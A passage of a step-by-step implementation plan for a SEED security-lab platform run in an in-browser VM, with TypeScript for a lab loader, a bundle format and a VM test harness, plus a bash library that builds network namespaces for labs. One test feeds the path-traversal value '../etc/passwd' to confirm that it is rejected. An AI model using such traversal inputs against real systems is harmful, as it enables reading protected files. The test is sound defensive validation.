    else if (text(f).startsWith("#")) problems.push(`${f.path} must not start with a heading: the page shows the title from lab.json`);
  }
  for (const f of files.filter((f) => f.path.startsWith("checks/"))) {
    const m = /^checks\/([0-9]{2})\.sh$/.exec(f.path);
    const task = m ? manifest.tasks.find((t) => t.id === m[1]) : undefined;
    if (!task?.check) problems.push(`${f.path} belongs to no task with check: true`);
  }
  if (problems.length > 0) throw new Error(`${dir}:\n  ${problems.join("\n  ")}`);
  return { dir, manifest, files };
}

export async function loadLabs(labsDir: string = LABS_DIR): Promise<Lab[]> {
  if (!existsSync(labsDir)) return [];
  const names = (await readdir(labsDir, { withFileTypes: true }))
    .filter((e) => e.isDirectory())
    .map((e) => e.name)
    .sort();
  return Promise.all(names.map((name) => loadLab(join(labsDir, name))));
}
```

- [ ] **Step 5: Run the loader tests**

Run: `node --test test/load.test.ts`
Expected: 15 tests pass.

- [ ] **Step 6: Write the failing bundle tests**

`test/bundle.test.ts`:

```ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { ROOT } from "../src/paths.ts";
import { loadLab, type Lab } from "../src/lab/load.ts";
import { bundleToTree, inBundle, makeBundle, type Bundle } from "../src/lab/bundle.ts";

const FIXTURE = join(ROOT, "test", "fixtures", "labs", "hello");

test("the bundle holds what the guest needs, and nothing else", async () => {
  const bundle = makeBundle(await loadLab(FIXTURE));
  assert.equal(bundle.v, 1);
  assert.equal(bundle.id, "hello");
  assert.deepEqual(Object.keys(bundle.files), [
    "checks/01.sh",
    "files/blob.bin",
    "files/hello.txt",
    "files/run.sh",
    "lab.json",
    "lib/greet.sh",
    "setup.sh",
  ]);
  for (const path of ["intro.md", "build.sh", "service/hello.c", "tasks/01-say-hello.md"]) assert.equal(inBundle(path), false, path);
});

test("text stays text, and binary files become base64 that round-trips", async () => {
  const lab = await loadLab(FIXTURE);
  const bundle = makeBundle(lab);
  assert.deepEqual(bundle.files["files/hello.txt"], { text: "Hello from the fixture lab.\n" });
  assert.ok(bundle.files["files/blob.bin"].base64);
  const tree = bundleToTree(JSON.parse(JSON.stringify(bundle)) as Bundle) as any;
  assert.deepEqual(tree.files["blob.bin"], lab.files.find((f) => f.path === "files/blob.bin")?.data);
  assert.equal(tree.files["hello.txt"], "Hello from the fixture lab.\n");
  assert.equal(typeof tree.checks["01.sh"], "string");
});

test("prebuilt files go under prebuilt/", async () => {
  const bundle = makeBundle(await loadLab(FIXTURE), [{ path: "hello", data: new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0]) }]);
  assert.ok(bundle.files["prebuilt/hello"].base64);
});

test("invalid UTF-8 becomes base64, and a byte-order mark is kept", () => {
  const lab = (data: Uint8Array): Lab => ({ dir: "/x", manifest: { id: "x" } as Lab["manifest"], files: [{ path: "files/f", data }] });
  assert.ok(makeBundle(lab(new Uint8Array([0xff, 0x41]))).files["files/f"].base64);
  assert.equal(makeBundle(lab(new Uint8Array([0xef, 0xbb, 0xbf, 0x41]))).files["files/f"].text, "\uFEFFA");
});

test("bundleToTree rejects bad paths, clashes and other versions", () => {
  const b = (files: Bundle["files"], v = 1): Bundle => ({ v: v as 1, id: "x", files });
  assert.throws(() => bundleToTree(b({ "../etc/passwd": { text: "" } })), /bad path/);
  assert.throws(() => bundleToTree(b({ "a": { text: "" }, "a/b": { text: "" } })), /under a file/);
  assert.throws(() => bundleToTree(b({}, 2)), /unknown version 2/);
});
```

- [ ] **Step 7: Run them to see them fail**

Run: `node --test test/bundle.test.ts`
Expected: FAIL, cannot find module `../src/lab/bundle.ts`.

- [ ] **Step 8: Implement the bundle**

`src/lab/bundle.ts` (no Node imports: the page will use it too):

```ts
// The lab bundle: the part of a lab package the guest needs, as one JSON file
// (labs/<id>/bundle.json on the site), mounted read-only at /opt/seed/lab.
import type { FsTree } from "unkernel/node";
import type { Lab, LabFile } from "./load.ts";

export interface BundleFile {
  text?: string;
  base64?: string;
}

export interface Bundle {
  v: 1;
  id: string;
  /** Paths relative to /opt/seed/lab, sorted. */
  files: Record<string, BundleFile>;
}

/** Whether a lab file goes into the bundle (spec section 6). */
export function inBundle(path: string): boolean {
  return path === "lab.json" || path === "setup.sh" || /^(checks|lib|files)\//.test(path);
}

const utf8 = new TextDecoder("utf-8", { fatal: true, ignoreBOM: true });

function toBase64(data: Uint8Array): string {
  let s = "";
  for (let i = 0; i < data.length; i += 0x8000) s += String.fromCharCode(...data.subarray(i, i + 0x8000));
  return btoa(s);
}

function fromBase64(b64: string): Uint8Array {
  const s = atob(b64);
  const out = new Uint8Array(s.length);
  for (let i = 0; i < s.length; i++) out[i] = s.charCodeAt(i);
  return out;
}

function encode(data: Uint8Array): BundleFile {
  if (!data.includes(0)) {
    try {
      return { text: utf8.decode(data) };
    } catch {
      // Not UTF-8: base64 below.
    }
  }
  return { base64: toBase64(data) };
}

export function makeBundle(lab: Lab, prebuilt: LabFile[] = []): Bundle {
  const files: Record<string, BundleFile> = {};
  for (const f of lab.files) if (inBundle(f.path)) files[f.path] = encode(f.data);
  for (const f of prebuilt) files[`prebuilt/${f.path}`] = encode(f.data);
  const sorted: Record<string, BundleFile> = {};
  for (const key of Object.keys(files).sort()) sorted[key] = files[key];
  return { v: 1, id: lab.manifest.id, files: sorted };
}

/** The bundle as a file tree for createKernel's `mounts`. */
export function bundleToTree(bundle: Bundle): FsTree {
  if (bundle.v !== 1) throw new Error(`bundle ${bundle.id}: unknown version ${bundle.v}`);
  const root: FsTree = {};
  for (const [path, file] of Object.entries(bundle.files)) {
    const parts = path.split("/");
    if (parts.some((p) => p === "" || p === "." || p === "..")) throw new Error(`bundle ${bundle.id}: bad path ${path}`);
    let dir = root;
    for (const part of parts.slice(0, -1)) {
      const next = (dir[part] ??= {});
      if (typeof next === "string" || typeof next === "function" || next instanceof Uint8Array) {
        throw new Error(`bundle ${bundle.id}: ${path} is under a file`);
      }
      dir = next;
    }
    const name = parts[parts.length - 1];
    if (name in dir) throw new Error(`bundle ${bundle.id}: ${path} is under a file or given twice`);
    dir[name] = file.text ?? fromBase64(file.base64 ?? "");
  }
  return root;
}
```

`Object.entries` keeps insertion order, so in the clash test the file `a` already exists when the loop reaches `a/b`, which hits the `is under a file` branch. In the other order, `a/b` first, the `given twice` branch catches it.

- [ ] **Step 9: Write the content test for real labs**

`test/labs-content.test.ts` (it has nothing to check until Task 9 adds the first lab, then covers every lab):

```ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { loadLabs } from "../src/lab/load.ts";

test("every lab in labs/ meets the package contract", async () => {
  const labs = await loadLabs();
  for (const lab of labs) {
    const intro = lab.files.find((f) => f.path === "intro.md");
    assert.ok(intro && intro.data.length > 0, `${lab.manifest.id}: intro.md is empty`);
  }
});
```

- [ ] **Step 10: Run all fast tests and the type check**

Run: `npm test && npm run typecheck`
Expected: all tests pass (paths, manifest, load, bundle, labs-content). `tsc` exits 0.

- [ ] **Step 11: Commit**

```bash
git add src/lab test/load.test.ts test/bundle.test.ts test/labs-content.test.ts test/fixtures
git commit -m "feat: lab package loader, bundle format and fixture lab

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 4: VM harness

**Files:**
- Create: `src/vm/boot.ts`
- Test: `test/vm/harness.test.ts`

**Interfaces:**
- Consumes: `OUT`, `diskPath()` (Task 1).
- Produces:
  ```ts
  interface BootOptions { distro?: string; memoryMiB?: number /*512*/; cpus?: number /*2*/; dataDisk?: string;
    mounts?: MountsOption; cmdline?: string /* appended to the bundled one */; net?: boolean }
  interface Vm { vm: KernelInstance; promptMs: number; bytesReadAtPrompt: number; console(): string; stop(): Promise<void> }
  interface RunOptions { user?: string /*root*/; cwd?: string; input?: string | Uint8Array; timeoutMs?: number /*60000*/ }
  interface RunResult { stdout: string; stderr: string; exitCode: number | null; signal: number | null; ms: number }
  function kernelModule(smp: boolean): Promise<WebAssembly.Module>   // compiled once per process
  function debianImage(): Promise<string>       // unkernel's stock Debian image, cached in out/cache
  function newDataDisk(path: string): Promise<void>  // a sparse 4 GiB ext4 (kwdata) from the bundled template; path must not exist
  function bootVm(opts?: BootOptions): Promise<Vm>   // resolves once a program runs in the guest
  function run(vm: KernelInstance, script: string, opts?: RunOptions): Promise<RunResult>  // bash -c
  function sh(vm: KernelInstance, script: string, opts?: RunOptions): Promise<string>  // run(), throws unless exit 0
  function stream(vm: KernelInstance, file: string, args: string[], opts?: { user?: string }): Promise<number | null>
  ```

- [ ] **Step 1: Write the failing test**

`test/vm/harness.test.ts`. It boots unkernel's stock Debian, because WebSeed's disk does not exist yet:

```ts
import { describe, test, before } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { bootVm, debianImage, newDataDisk, run, sh, stream } from "../../src/vm/boot.ts";

describe("the VM harness, on unkernel's Debian", { timeout: 600_000 }, () => {
  let distro: string;
  before(async () => {
    distro = await debianImage();
  });

  test("boots, runs programs as root and as a user, and times out runs", async () => {
    const m = await bootVm({ distro });
    try {
      assert.ok(m.promptMs > 0 && m.bytesReadAtPrompt > 0);
      assert.equal((await sh(m.vm, "uname -m")).trim(), "aarch64");
      assert.equal((await sh(m.vm, "id -un")).trim(), "root");
      assert.equal((await sh(m.vm, "id -un", { user: "user" })).trim(), "user");
      assert.equal((await run(m.vm, "echo out; echo err >&2; exit 3")).exitCode, 3);
      assert.equal(await sh(m.vm, "cat", { input: "piped" }), "piped");
      await assert.rejects(run(m.vm, "sleep 30", { timeoutMs: 1000 }));
      await assert.rejects(sh(m.vm, "exit 1"), /exit 1: exit 1/);
      assert.equal(await stream(m.vm, "bash", ["-c", "echo streamed; exit 4"]), 4);
    } finally {
      await m.stop();
    }
  });

  test("mounts host trees, and keeps data-disk changes across boots", async () => {
    const dir = await mkdtemp(join(tmpdir(), "webseed-harness-"));
    const data = join(dir, "data.img");
    try {
      await newDataDisk(data);
      let m = await bootVm({ distro, dataDisk: data, mounts: { "/opt/t": { fs: { "a.txt": "hello" }, readOnly: true } } });
      try {
        assert.equal(await sh(m.vm, "cat /opt/t/a.txt"), "hello");
        await sh(m.vm, "echo kept > /root/marker");
        await m.vm.sync();
      } finally {
        await m.stop();
      }
      m = await bootVm({ distro, dataDisk: data });
      try {
        assert.equal((await sh(m.vm, "cat /root/marker")).trim(), "kept");
      } finally {
        await m.stop();
      }
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  });

  test("appends to the kernel command line", async () => {
    const m = await bootVm({ distro, cmdline: "webseed.test=1" });
    try {
      assert.match(await sh(m.vm, "cat /proc/cmdline"), /webseed\.test=1/);
    } finally {
      await m.stop();
    }
  });
});
```

- [ ] **Step 2: Run it to see it fail**

Run: `node --test test/vm/harness.test.ts`
Expected: FAIL, cannot find module `../../src/vm/boot.ts`.

- [ ] **Step 3: Implement**

`src/vm/boot.ts`:

```ts
// Boots unkernel under Node for the disk build and the tests: the SDK the site
// uses, with disks as files instead of URLs.
import { existsSync } from "node:fs";
import { join } from "node:path";
import {
  bundledBoot,
  bundledKernelUrl,
  createImageFromKwsparse,
  createKernel,
  directBackend,
  fetchDistro,
  loadKernelModule,
  type KernelInstance,
  type MountsOption,
} from "unkernel/node";
import { OUT, diskPath } from "../paths.ts";

export interface BootOptions {
  /** The distro image (default: diskPath()). */
  distro?: string;
  memoryMiB?: number;
  cpus?: number;
  /** A data disk image (newDataDisk()). Without one, the root's changes stay in memory. */
  dataDisk?: string;
  mounts?: MountsOption;
  /** Appended to the bundled kernel's command line. */
  cmdline?: string;
  /** The host's network (disk builds only: labs run without one). */
  net?: boolean;
}

export interface Vm {
  vm: KernelInstance;
  /** From createKernel() to the first program run in the guest: the shell prompt's equivalent. */
  promptMs: number;
  /** Bytes read from the disks by then. */
  bytesReadAtPrompt: number;
  /** The last 64 KiB of the console and the SDK's log, for failure messages. */
  console(): string;
  /** Stops the machine at once. Call vm.sync() first to keep the data disk's latest writes. */
  stop(): Promise<void>;
}

export interface RunOptions {
  /** Default root. */
  user?: string;
  cwd?: string;
  input?: string | Uint8Array;
  /** Default 60 s. The program is killed after it. */
  timeoutMs?: number;
}

export interface RunResult {
  stdout: string;
  stderr: string;
  exitCode: number | null;
  signal: number | null;
  ms: number;
}

const modules = new Map<boolean, Promise<WebAssembly.Module>>();

/** The bundled kernel, compiled once per process: the SMP build for more than one CPU. */
export function kernelModule(smp: boolean): Promise<WebAssembly.Module> {
  let m = modules.get(smp);
  if (!m) {
    m = loadKernelModule(bundledKernelUrl, { smp });
    modules.set(smp, m);
  }
  return m;
}

/** unkernel's stock Debian image for this unkernel version, downloaded once into out/cache. */
export function debianImage(): Promise<string> {
  return fetchDistro("debian", { cacheDir: join(OUT, "cache") });
}

/**
 * A new data disk from the bundled template: a sparse 4 GiB ext4 labelled
 * kwdata. The guest keeps each distro's root changes under /data/distros/<name>/.
 * Both kernel builds carry the template (the SMP patch keeps the unkernel.*
 * sections), so this uses the SMP one most VMs boot.
 */
export async function newDataDisk(path: string): Promise<void> {
  const { datadisk } = bundledBoot(await kernelModule(true));
  if (!datadisk) throw new Error("the bundled kernel has no data disk template");
  await createImageFromKwsparse(path, datadisk);
}

export async function bootVm(opts: BootOptions = {}): Promise<Vm> {
  const distro = opts.distro ?? diskPath();
  if (!existsSync(distro)) throw new Error(`${distro} does not exist: run "npm run disk:build", or set WEBSEED_DISK`);
  const cpus = opts.cpus ?? 2;
  const kernel = await kernelModule(cpus > 1);
  let cmdline: string | undefined;
  if (opts.cmdline) {
    const base = bundledBoot(kernel).cmdline;
    if (!base) throw new Error("the bundled kernel has no command line");
    cmdline = `${base} ${opts.cmdline}`;
  }
  let log = "";
  const keep = (s: string) => {
    log = (log + s).slice(-65536);
  };
  const decoder = new TextDecoder();
  const t0 = performance.now();
  const vm = await createKernel({
    kernel,
    distro,
    cpus,
    memoryMiB: opts.memoryMiB ?? 512,
    disks: opts.dataDisk ? [{ kind: "file", path: opts.dataDisk }] : [],
    ...(opts.mounts ? { mounts: opts.mounts } : {}),
    ...(opts.net ? { net: directBackend() } : {}),
    ...(cmdline ? { cmdline } : {}),
    onOutput: (bytes) => keep(decoder.decode(bytes, { stream: true })),
    log: (msg) => keep(`[unkernel] ${msg}\n`),
  });
  try {
    // exec() waits for the guest's terminal server and the host mounts.
    await vm.exec("true", [], { user: "root", timeout: 120_000 });
  } catch (e) {
    await vm.stop().catch(() => undefined);
    throw new Error(`the guest did not start: ${(e as Error).message}\n--- console ---\n${log}`);
  }
  return {
    vm,
    promptMs: performance.now() - t0,
    bytesReadAtPrompt: vm.stats().block.bytesRead,
    console: () => log,
    stop: async () => {
      await vm.stop();
    },
  };
}

/** Runs a bash script in the guest and returns what it printed and how it ended. */
export async function run(vm: KernelInstance, script: string, opts: RunOptions = {}): Promise<RunResult> {
  const t0 = performance.now();
  const r = await vm.exec("bash", ["-c", script], {
    user: opts.user ?? "root",
    signal: AbortSignal.timeout(opts.timeoutMs ?? 60_000),
    ...(opts.cwd !== undefined ? { cwd: opts.cwd } : {}),
    ...(opts.input !== undefined ? { input: opts.input } : {}),
  });
  return { stdout: r.stdout, stderr: r.stderr, exitCode: r.exitCode, signal: r.signal, ms: performance.now() - t0 };
}

/** run(), failing unless the script exits 0. Returns its stdout. */
export async function sh(vm: KernelInstance, script: string, opts: RunOptions = {}): Promise<string> {
  const r = await run(vm, script, opts);
  if (r.exitCode !== 0) {
    const how = r.exitCode === null ? `signal ${r.signal}` : `exit ${r.exitCode}`;
    throw new Error(`${how}: ${script}\n--- stdout ---\n${r.stdout}\n--- stderr ---\n${r.stderr}`);
  }
  return r.stdout;
}

/** Runs a program with its output passed through to this process's. Resolves with its exit code (null for a signal). */
export async function stream(vm: KernelInstance, file: string, args: string[], opts: { user?: string } = {}): Promise<number | null> {
  const p = await vm.spawn(file, args, { pty: false, user: opts.user ?? "root" });
  await p.stdin.close();
  const pump = async (from: ReadableStream<Uint8Array>, to: NodeJS.WriteStream) => {
    const reader = from.getReader();
    for (;;) {
      const { value, done } = await reader.read();
      if (done) return;
      to.write(value);
    }
  };
  await Promise.all([pump(p.stdout, process.stdout), pump(p.stderr, process.stderr)]);
  const end = await p.ended;
  return end.type === "exit" ? end.code : null;
}
```

The `sh(m.vm, "exit 1")` assertion expects the message `exit 1: exit 1`: the exit status, a colon, then the script.

- [ ] **Step 4: Run the test (network for the first download)**

Run: `node --test test/vm/harness.test.ts`
Expected: 3 tests pass. The first run downloads unkernel's Debian image into `out/cache/`.

- [ ] **Step 5: Type check and commit**

```bash
npm run typecheck
git add src/vm/boot.ts test/vm/harness.test.ts
git commit -m "feat: VM harness for builds and tests under Node

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 5: Guest helpers

**Files:**
- Create: `disk/rootfs/usr/local/lib/seed/lab.sh`, `disk/rootfs/usr/local/lib/seed/hostrc`, `disk/rootfs/usr/local/bin/seedsh`, `disk/rootfs/usr/local/bin/seedhosts`, `disk/rootfs/usr/local/bin/seedview`
- Test: `test/vm/helpers.test.ts`. It runs on unkernel's stock Debian, with `disk/rootfs` mounted, so the helpers are tested before the disk exists. `seedview` needs Python, so Task 6 tests it on the built disk.

**Interfaces:**
- Consumes: `bootVm`, `debianImage`, `run`, `sh` (Task 4).
- Produces the shell API used by every `setup.sh` (`. /usr/local/lib/seed/lab.sh`):
  - `seed_lab_files`: copies `/opt/seed/lab/files/` to `/home/seed/lab` once. Directories become 755, files 644, and files starting with `#!` 755, all owned by `seed`.
  - `seed_install SRC DST`: `install -D -m 0755` unless DST already has the same bytes.
  - `seed_in HOST CMD...`: runs CMD in HOST's network namespace (`-` = main).
  - `seed_addr ADDR/PREFIX`: an address on the dummy interface `seed0` in the main namespace.
  - `seed_lan BRIDGE [ADDR/PREFIX]`: a bridge in the main namespace.
  - `seed_host NAME BRIDGE ADDR/PREFIX [GATEWAY]`: namespace NAME, whose `eth0` is a veth whose main end, `v-NAME`, is on BRIDGE. Plus `lo` up and a default route.
  - `seed_daemon NAME HOST DIR CMD...`: CMD started once per boot, in HOST, in DIR, in its own session. Its output is appended to `/var/log/seed/NAME.log`, and its pid is in `/run/seed/NAME.pid`.
  - `seed_wait_tcp HOST PORT [ADDR]`: returns 0 once something in HOST listens on PORT (on ADDR), or 1 after 10 s with a message on stderr.
  - Commands: `seedsh HOST` (root shell in HOST, prompt `root@HOST:~#`), `seedhosts` (`NAME ADDR...` lines, `main` first), and `seedview FILE.bmp [WIDTH]`.

- [ ] **Step 1: Write the failing test**

`test/vm/helpers.test.ts`:

```ts
import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { nodeFs } from "unkernel/node";
import { ROOT } from "../../src/paths.ts";
import { bootVm, debianImage, run, sh, type Vm } from "../../src/vm/boot.ts";

const LIB = ". /usr/local/lib/seed/lab.sh; set -euo pipefail; ";
const PERL_LISTENER = `perl -MSocket -e 'socket(S, PF_INET, SOCK_STREAM, 0) or die; setsockopt(S, SOL_SOCKET, SO_REUSEADDR, 1); bind(S, sockaddr_in(4444, INADDR_ANY)) or die; listen(S, 5) or die; sleep 1000'`;

describe("lab.sh, seedsh and seedhosts on unkernel's Debian", { timeout: 900_000 }, () => {
  let m: Vm;
  before(async () => {
    m = await bootVm({
      distro: await debianImage(),
      mounts: {
        "/opt/rootfs": { fs: nodeFs(join(ROOT, "disk", "rootfs")), readOnly: true },
        "/opt/seed/lab": { fs: { files: { "a.txt": "A\n", "run.py": "#!/usr/bin/env python3\n", sub: { "b.txt": "B\n" } } }, readOnly: true },
      },
    });
    // What provision.sh does on the real disk.
    await sh(m.vm, [
      "useradd --create-home --shell /bin/bash seed",
      "ln -sfn /opt/rootfs/usr/local/lib/seed /usr/local/lib/seed",
      "install -m 0755 /opt/rootfs/usr/local/bin/seedsh /opt/rootfs/usr/local/bin/seedhosts /usr/local/bin/",
      "printf 'seed ALL=(ALL:ALL) NOPASSWD: ALL\\n' > /etc/sudoers.d/seed",
      "chmod 440 /etc/sudoers.d/seed",
    ].join(" && "));
  });
  after(async () => {
    await m?.stop();
  });

  test("seed_lab_files copies once, owned by seed, with scripts executable", async () => {
    await sh(m.vm, LIB + "seed_lab_files");
    assert.equal(
      await sh(m.vm, "cd /home/seed/lab && stat -c '%n %U %a' . a.txt run.py sub sub/b.txt"),
      ". seed 755\na.txt seed 644\nrun.py seed 755\nsub seed 755\nsub/b.txt seed 644\n",
    );
    await sh(m.vm, "echo changed > /home/seed/lab/a.txt");
    await sh(m.vm, LIB + "seed_lab_files");
    assert.equal(await sh(m.vm, "cat /home/seed/lab/a.txt"), "changed\n");
  });

  test("seed_install replaces a program only when it differs", async () => {
    await sh(m.vm, "printf one > /tmp/p1; printf two > /tmp/p2");
    await sh(m.vm, LIB + "seed_install /tmp/p1 /opt/seed/run/x/prog");
    assert.equal(await sh(m.vm, "stat -c %a /opt/seed/run/x/prog; cat /opt/seed/run/x/prog"), "755\none");
    const inode = await sh(m.vm, "stat -c %i /opt/seed/run/x/prog");
    await sh(m.vm, LIB + "seed_install /tmp/p1 /opt/seed/run/x/prog");
    assert.equal(await sh(m.vm, "stat -c %i /opt/seed/run/x/prog"), inode);
    await sh(m.vm, LIB + "seed_install /tmp/p2 /opt/seed/run/x/prog");
    assert.equal(await sh(m.vm, "cat /opt/seed/run/x/prog"), "two");
  });

  test("seed_addr adds an address once", async () => {
    await sh(m.vm, LIB + "seed_addr 10.9.0.80/24; seed_addr 10.9.0.80/24; seed_addr 10.9.0.81/24");
    assert.equal((await sh(m.vm, "ip -4 -o addr show dev seed0 | grep -c ' 10.9.0.80/24 '")).trim(), "1");
    assert.match(await sh(m.vm, "ip -4 -o addr show dev seed0"), / 10\.9\.0\.81\/24 /);
  });

  test("seed_lan and seed_host build a LAN of namespaces, idempotently", async () => {
    const lan = LIB + "seed_lan seednet 10.9.0.1/24; seed_host hosta seednet 10.9.0.5/24 10.9.0.1; seed_host hostb seednet 10.9.0.6/24 10.9.0.1";
    await sh(m.vm, lan);
    await sh(m.vm, lan);
    assert.equal((await sh(m.vm, "ip -n hosta -4 -o addr show dev eth0 | wc -l")).trim(), "1");
    assert.match(await sh(m.vm, "ip -n hosta -4 -o addr show dev eth0"), / 10\.9\.0\.5\/24 /);
    assert.match(await sh(m.vm, "ip -n hosta route show default"), /default via 10\.9\.0\.1 dev eth0/);
    assert.match(await sh(m.vm, "ip -o link show v-hosta"), /master seednet/);
    // Through the bridge: a closed port answers with a reset, so ARP and IP work.
    const toB = await run(m.vm, "ip netns exec hosta bash -c 'exec 3<>/dev/tcp/10.9.0.6/9' 2>&1");
    assert.match(toB.stdout, /Connection refused/);
    assert.match(await sh(m.vm, "ip -n hosta neigh show 10.9.0.6"), /lladdr/);
    const toMain = await run(m.vm, "ip netns exec hosta bash -c 'exec 3<>/dev/tcp/10.9.0.1/9' 2>&1");
    assert.match(toMain.stdout, /Connection refused/);
  });

  test("seed_daemon starts once, in the host, and outlives setup", async () => {
    const start = LIB + "seed_daemon sleeper hosta /tmp sleep 1000";
    await sh(m.vm, start);
    const pid = (await sh(m.vm, "cat /run/seed/sleeper.pid")).trim();
    await sh(m.vm, start);
    assert.equal((await sh(m.vm, "cat /run/seed/sleeper.pid")).trim(), pid);
    assert.equal((await sh(m.vm, `ps -o comm= -p ${pid}`)).trim(), "sleep");
    assert.equal((await sh(m.vm, "pgrep -c -x sleep")).trim(), "1");
    assert.equal(await sh(m.vm, `readlink /proc/${pid}/ns/net`), await sh(m.vm, "ip netns exec hosta readlink /proc/self/ns/net"));
  });

  test("seed_daemon appends output to its log", async () => {
    await sh(m.vm, LIB + "seed_daemon echoer - / bash -c 'echo hello-log'");
    assert.match(
      await sh(m.vm, "for i in $(seq 50); do grep -q hello-log /var/log/seed/echoer.log && break; sleep 0.1; done; cat /var/log/seed/echoer.log"),
      /hello-log/,
    );
  });

  test("seed_wait_tcp waits for a listener, on an address if given", async () => {
    const none = await run(m.vm, LIB + "seed_wait_tcp hostb 4444", { timeoutMs: 30_000 });
    assert.equal(none.exitCode, 1);
    assert.match(none.stderr, /nothing listens on port 4444 in hostb/);
    await sh(m.vm, LIB + `seed_daemon listener hostb / ${PERL_LISTENER}`);
    await sh(m.vm, LIB + "seed_wait_tcp hostb 4444");
    await sh(m.vm, LIB + "seed_wait_tcp hostb 4444 0.0.0.0");
    const wrong = await run(m.vm, LIB + "seed_wait_tcp hostb 4444 10.9.0.77", { timeoutMs: 30_000 });
    assert.equal(wrong.exitCode, 1);
  });

  test("seedsh opens a root shell in the host's namespace", async () => {
    const out = await sh(m.vm, "seedsh hosta", {
      user: "seed",
      input: 'ip -4 -o addr show dev eth0\nid -un\necho "PS1=$PS1"\nexit\n',
    });
    assert.match(out, / 10\.9\.0\.5\/24 /);
    assert.match(out, /^root$/m);
    assert.match(out, /PS1=\\u@hosta:\\w\\\$ /);
    const bad = await run(m.vm, "seedsh nosuch", { user: "seed" });
    assert.equal(bad.exitCode, 1);
    assert.match(bad.stderr, /no host named nosuch/);
  });

  test("seedhosts lists the hosts and their addresses", async () => {
    const out = await sh(m.vm, "seedhosts", { user: "seed" });
    assert.match(out, /^main +.*10\.9\.0\.1/m);
    assert.match(out, /^hosta +10\.9\.0\.5$/m);
    assert.match(out, /^hostb +10\.9\.0\.6$/m);
  });
});
```

- [ ] **Step 2: Run it to see it fail**

Run: `node --test test/vm/helpers.test.ts`
Expected: FAIL. `before` cannot mount `disk/rootfs` because it does not exist yet, or the first test fails because `/usr/local/lib/seed/lab.sh` does not exist.

- [ ] **Step 3: Write `lab.sh`**

`disk/rootfs/usr/local/lib/seed/lab.sh`:

```bash
# /usr/local/lib/seed/lab.sh: sourced, as root, by every lab's setup.sh.
# Builds what SEED's docker-compose files build, from plain processes and bare
# network namespaces. Every function is idempotent: setup.sh runs at every
# boot, and may run twice.

SEED_LAB=/opt/seed/lab       # the lab's bundle (read-only)
SEED_HOME=/home/seed/lab     # the student's copy of the lab's files

# seed_lab_files: copy the bundle's files/ to /home/seed/lab, the first time
# only. A bundle carries no file modes: directories become 755, files 644, and
# files that start with "#!" 755.
seed_lab_files() {
	[ ! -e "$SEED_HOME" ] || return 0
	local tmp
	tmp=$(mktemp -d /home/seed/.lab.XXXXXX)
	[ ! -d "$SEED_LAB/files" ] || cp -R "$SEED_LAB/files/." "$tmp/"
	find "$tmp" -type d -exec chmod 755 {} +
	find "$tmp" -type f -exec chmod 644 {} +
	find "$tmp" -type f -print0 | while IFS= read -r -d '' f; do
		[ "$(head -c 2 "$f")" != '#!' ] || chmod 755 "$f"
	done
	chown -R seed:seed "$tmp"
	mv "$tmp" "$SEED_HOME"
}

# seed_install SRC DST: install a program (mode 755), unless DST already has
# the same bytes (a running program cannot be replaced).
seed_install() {
	cmp -s "$1" "$2" 2>/dev/null || install -D -m 0755 "$1" "$2"
}

# seed_in HOST COMMAND...: run COMMAND in HOST's network namespace ("-": the
# main one).
seed_in() {
	local host=$1
	shift
	if [ "$host" = - ]; then "$@"; else ip netns exec "$host" "$@"; fi
}

# seed_addr ADDR/PREFIX: a handout address on the dummy interface seed0 in the
# main namespace, for a service that needs its address but not its own stack.
seed_addr() {
	ip link show seed0 >/dev/null 2>&1 || ip link add seed0 type dummy
	ip link set seed0 up
	ip -4 -o addr show dev seed0 | grep -F " $1 " >/dev/null || ip addr add "$1" dev seed0
}

# seed_lan BRIDGE [ADDR/PREFIX]: a LAN, as a bridge in the main namespace. The
# main namespace plays SEED's attacker (network_mode: host): sniffing on the
# bridge sees every frame it forwards.
seed_lan() {
	ip link show "$1" >/dev/null 2>&1 || ip link add "$1" type bridge
	ip link set "$1" up
	[ -z "${2:-}" ] || ip -4 -o addr show dev "$1" | grep -F " $2 " >/dev/null || ip addr add "$2" dev "$1"
}

# seed_host NAME BRIDGE ADDR/PREFIX [GATEWAY]: a host on BRIDGE: a network
# namespace whose eth0 is a veth (main end v-NAME), with a default route via
# GATEWAY when given.
seed_host() {
	local name=$1 br=$2 addr=$3 gw=${4:-}
	[ -e "/run/netns/$name" ] || ip netns add "$name"
	ip link show "v-$name" >/dev/null 2>&1 || ip link add "v-$name" type veth peer name eth0 netns "$name"
	ip link set "v-$name" master "$br" up
	ip -n "$name" link set lo up
	ip -n "$name" link set eth0 up
	ip -n "$name" -4 -o addr show dev eth0 | grep -F " $addr " >/dev/null || ip -n "$name" addr add "$addr" dev eth0
	[ -z "$gw" ] || ip -n "$name" route replace default via "$gw"
}

# seed_daemon NAME HOST DIR COMMAND...: start COMMAND once per boot, in HOST's
# namespace ("-": the main one), in DIR, in a session of its own so it
# outlives setup.sh. Output is appended to /var/log/seed/NAME.log, and the pid
# is in /run/seed/NAME.pid. setsid and "ip netns exec" both exec without
# forking, so the pid is the daemon's own.
seed_daemon() {
	local name=$1 host=$2 dir=$3 pid
	shift 3
	mkdir -p /run/seed /var/log/seed
	pid=$(cat "/run/seed/$name.pid" 2>/dev/null) || pid=
	if [ -n "$pid" ] && kill -0 "$pid" 2>/dev/null; then return 0; fi
	if [ "$host" = - ]; then
		(cd "$dir" && exec setsid "$@" >>"/var/log/seed/$name.log" 2>&1 </dev/null) &
	else
		(cd "$dir" && exec setsid ip netns exec "$host" "$@" >>"/var/log/seed/$name.log" 2>&1 </dev/null) &
	fi
	echo $! >"/run/seed/$name.pid"
}

# seed_wait_tcp HOST PORT [ADDR]: wait up to 10 s until something in HOST's
# namespace ("-": the main one) listens on PORT (on ADDR, when given).
seed_wait_tcp() {
	local host=$1 port=$2 addr=${3:-} i
	for i in $(seq 100); do
		seed_in "$host" ss -Hltn | awk '{print $4}' | grep -x "${addr:-.*}:$port" >/dev/null && return 0
		sleep 0.1
	done
	echo "seed: nothing listens on port $port in ${host/#-/the main namespace}" >&2
